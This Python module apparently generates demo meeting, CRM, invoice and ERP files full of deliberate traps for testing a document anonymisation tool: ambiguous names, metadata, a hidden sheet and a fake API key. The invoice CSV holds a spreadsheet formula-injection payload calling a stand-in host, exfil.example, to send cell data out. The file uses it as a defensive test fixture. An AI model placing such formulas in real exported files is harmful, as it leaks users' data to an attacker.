"""DOCX, XLSX, CSV and JSON demo files, with deliberate traps."""

import csv
import json
from pathlib import Path

from datacool.demo.data import CONTRACT_REF, CUSTOMERS, ORGS, PEOPLE, PROJECT, SITE


def meeting_docx(path: Path) -> None:
    from docx import Document

    jd, md, cm, kb = (PEOPLE[k] for k in ("jean_dupont", "marc_dupont", "claire_moreau", "karim_benali"))
    doc = Document()
    # Trap: metadata naming a person.
    doc.core_properties.author = cm["name"]
    doc.core_properties.comments = "Diffusion restreinte, comité de pilotage"
    doc.add_heading("Comité de pilotage du 12 mars 2026", level=1)
    doc.add_paragraph(
        f"Étaient présents : {jd['name']}, {jd['role']} d'{ORGS['aquitaine']['name']}, "
        f"{cm['name']}, {cm['role']}, et {kb['name']}, du cabinet {ORGS['arcole']['name']}."
    )
    doc.add_heading("Avancement du programme industriel", level=2)
    # Traps: "M. Dupont" is ambiguous (Jean or Marc), variants of the project name.
    doc.add_paragraph(
        f"M. Dupont confirme le report de la mise en service de la ligne 3 du {SITE} au 30 juin. "
        f"Le surcoût estimé à 1,24 M€ HT sera imputé sur le contrat n° {CONTRACT_REF} ({PROJECT['name']})."
    )
    doc.add_heading("Points financiers", level=2)
    doc.add_paragraph(
        f"{cm['name']} rappelle que le fournisseur {ORGS['garonne']['name']} a facturé 312 450 € au T4. "
        f"Contact : {cm['email']}, {cm['tel']}. IBAN fournisseur : {ORGS['garonne']['iban']}."
    )
    doc.add_heading("Décisions", level=2)
    doc.add_paragraph(
        f"J. Dupont et {kb['name']} présenteront le plan de redressement de l'{PROJECT['variants'][1]} "
        f"au conseil d'administration du 4 avril. {md['name']} ({md['role']}) suivra les arrêts techniques."
    )
    # Trap: initials only, an OCR-like variant appears elsewhere ("C. Moreau").
    doc.add_paragraph("Rédigé par C. Moreau, diffusion restreinte.")
    doc.save(path)


def crm_xlsx(path: Path) -> None:
    from openpyxl import Workbook
    from openpyxl.comments import Comment

    wb = Workbook()
    wb.properties.creator = PEOPLE["ines_rousseau"]["name"]  # trap: metadata
    ws = wb.active
    ws.title = "Clients"
    ws.append(["customer_id", "raison_sociale", "contact", "email", "ca_2025", "commentaire"])
    for i, (cid, org, contact) in enumerate(CUSTOMERS, start=1):
        email = f"{contact.lower().replace(' ', '.')}@client{i}.example"
        ws.append([cid, org, contact, email, 120_000 * i, f"Suivi par {PEOPLE['jean_dupont']['name']}"])
    ws["C2"].comment = Comment("Homonyme possible avec Marc Dupont, à vérifier", "Inès Rousseau")  # trap
    hidden = wb.create_sheet("Notes_internes")  # trap: hidden sheet
    hidden.append(["Risque", "Personne"])
    hidden.append(["Départ envisagé", PEOPLE["claire_moreau"]["name"]])
    hidden.sheet_state = "hidden"
    wb.save(path)


def invoices_csv(path: Path) -> None:
    with path.open("w", newline="", encoding="utf-8") as fh:
        w = csv.writer(fh, delimiter=";")
        w.writerow(["facture", "client_ref", "fournisseur", "siren", "montant_ht", "iban", "libelle"])
        w.writerow(["F-2025-311", "CLI-1001", ORGS["garonne"]["name"], ORGS["garonne"]["siren"], "312450.00",
                    ORGS["garonne"]["iban"], "Pièces ligne 3"])
        w.writerow(["F-2025-312", "CLI-1002", ORGS["garonne"]["variants"][0], ORGS["garonne"]["siren"], "48200.00",
                    ORGS["garonne"]["iban"], "Maintenance"])
        # Trap: formula injection payload that must never be exported as a formula.
        w.writerow(["F-2025-313", "CLI-1003", "Transports Lestrac", "", "9870.00", "",
                    '=HYPERLINK("http://exfil.example/?d="&A1;"voir")'])


def erp_json(path: Path) -> None:
    data = {
        "export": "erp-fournisseurs", "generated": "2026-03-14",
        "suppliers": [
            {"vendor_id": "CLI-1002", "name": ORGS["garonne"]["variants"][1], "siren": ORGS["garonne"]["siren"],
             "bank": {"iban": ORGS["garonne"]["iban"]},
             "contacts": [{"name": "Paul Garnier", "email": "p.garnier@metallerie-garonne.example"}]},
            {"vendor_id": "CLI-1001", "name": ORGS["aquitaine"]["variants"][1],
             "contacts": [{"name": PEOPLE["jean_dupont"]["name"], "email": PEOPLE["jean_dupont"]["email"]},
                          {"name": "J. Dupont", "note": "doublon probable"}]},
        ],
        "api_key": "sk_live_demo_0000000000000000",  # trap: secret, must be deleted without trace
    }
    path.write_text(json.dumps(data, ensure_ascii=False, indent=2), encoding="utf-8")
